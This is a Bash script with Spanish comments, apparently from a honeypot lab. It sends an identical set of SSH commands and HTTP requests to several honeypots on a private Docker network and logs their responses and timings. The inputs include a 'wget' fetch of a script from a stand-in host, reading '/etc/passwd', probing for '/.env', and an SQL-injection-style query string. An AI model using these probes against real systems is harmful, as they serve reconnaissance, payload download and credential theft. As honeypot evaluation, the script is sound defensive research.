#!/usr/bin/env bash
# Batería fija de interacciones, idéntica contra cada honeypot, para poder
# comparar realismo y tiempos de respuesta (nivel de ampliación).
# Ejecutar: docker compose exec attacker /opt/ibertex/02_interact.sh
set -uo pipefail

TS=$(date +%Y%m%d_%H%M%S)
OUT="/results/interact_${TS}"
mkdir -p "$OUT"

# Cowrie rechaza root/root y root/123456 por defecto (userdb); Beelzebub acepta las de passwordRegex.
# Ibertex2026 la aceptan los dos.
PASS="Ibertex2026"
# Tiempo máximo por prueba. lab.sh lo sube a 300 s con CPU: así cada generación del LLM
# termina antes de la siguiente prueba y no se acumula una cola de respuestas abandonadas
# (Beelzebub no cancela la petición a Ollama cuando se cierra la sesión SSH).
TMAX=${INTERACT_TIMEOUT:-120}
SSH_TARGETS=("cowrie:172.25.0.11:2222" "beelzebub:172.25.0.13:22")
HTTP_TARGETS=("opencanary:http://172.25.0.12" "beelzebub:http://172.25.0.13" "galah:http://172.25.0.14:8080")

CMDS=("whoami" "id" "uname -a" "hostname" "cat /etc/passwd" "ls -la /var/www"
      "ps aux" "netstat -tulpn" "cat /etc/os-release" "wget http://198.51.100.7/x.sh")
PATHS=("/" "/wp-login.php" "/admin" "/.env" "/phpinfo.php" "/api/v1/shipments?id=1'")

TOTAL=$(( ${#SSH_TARGETS[@]} * ${#CMDS[@]} + ${#HTTP_TARGETS[@]} * ${#PATHS[@]} ))
N=0
T0=$(date +%s)

# Una línea por prueba: [n/total] honeypot protocolo prueba ... tiempo resultado
progress() { N=$((N + 1)); printf '  [%2d/%d] %-10s %-4s %-34s ' "$N" "$TOTAL" "$1" "$2" "${3:0:34}"; }
result()   { printf '%6.1f s  %s\n' "$1" "$2"; }
snippet()  { printf '%s' "$1" | tr -s '\r\n\t' '   ' | cut -c1-40; }

echo "  Límite por prueba: ${TMAX} s."
echo "  $TOTAL pruebas. Las de Beelzebub (SSH) y Galah (HTTP) las responde el LLM: ~1 s con GPU, 5-60 s con CPU."
echo

for t in "${SSH_TARGETS[@]}"; do
  IFS=: read -r name ip port <<< "$t"
  for c in "${CMDS[@]}"; do
    progress "$name" ssh "$c"
    start=$(date +%s.%N)
    resp=$(timeout "$TMAX" sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
           -o LogLevel=ERROR -o ConnectTimeout=10 -p "$port" "root@$ip" "$c" </dev/null 2>&1)
    rc=$?
    end=$(date +%s.%N)
    secs=$(python3 -c "print(round($end-$start,3))")
    if   [ $rc -eq 124 ];       then st="TIMEOUT (${TMAX} s)"
    elif [ -z "${resp//[[:space:]]/}" ]; then st="respuesta vacía"
    elif [ $rc -eq 255 ] || { [ $rc -ge 2 ] && [ $rc -le 7 ] && [ -z "$resp" ]; } || [[ "$resp" == ssh:* ]]; then
      # 255 = fallo de ssh; 2-7 sin salida = fallo de sshpass (contraseña, conexión...).
      # Cualquier otro código es la orden que falla DENTRO del honeypot: es una respuesta.
      st="ERROR: $(printf '%s' "$resp" | tr -s '\r\n' '  ' | tail -c 55)"
    else st="$(snippet "$resp")"; fi
    result "$secs" "$st"
    jq -nc --arg hp "$name" --arg cmd "$c" --arg out "$resp" --argjson rc "$rc" --argjson t "$secs" \
       '{honeypot:$hp, proto:"ssh", input:$cmd, output:$out, exit_code:$rc, seconds:$t}' >> "$OUT/ssh.jsonl"
  done
done

for t in "${HTTP_TARGETS[@]}"; do
  name=${t%%:*}; url=${t#*:}
  for p in "${PATHS[@]}"; do
    progress "$name" http "$p"
    : > "$OUT/body.tmp"
    curl -s -m "$((TMAX + 10))" -o "$OUT/body.tmp" -w '%{http_code} %{time_total}' "$url$p" > "$OUT/meta.tmp" || true
    read -r code secs < "$OUT/meta.tmp"
    if [ "$code" = "000" ]; then st="sin respuesta"; else st="HTTP $code  $(snippet "$(cat "$OUT/body.tmp")")"; fi
    result "$secs" "$st"
    jq -nc --arg hp "$name" --arg path "$p" --arg code "$code" --argjson t "$secs" \
       --rawfile body "$OUT/body.tmp" \
       '{honeypot:$hp, proto:"http", input:$path, status:$code, seconds:$t, output:$body}' >> "$OUT/http.jsonl"
  done
done

echo
echo "  Terminado en $(( $(date +%s) - T0 )) s."
rm -f "$OUT"/*.tmp
echo "[+] Resultados en $OUT (ssh.jsonl, http.jsonl)"
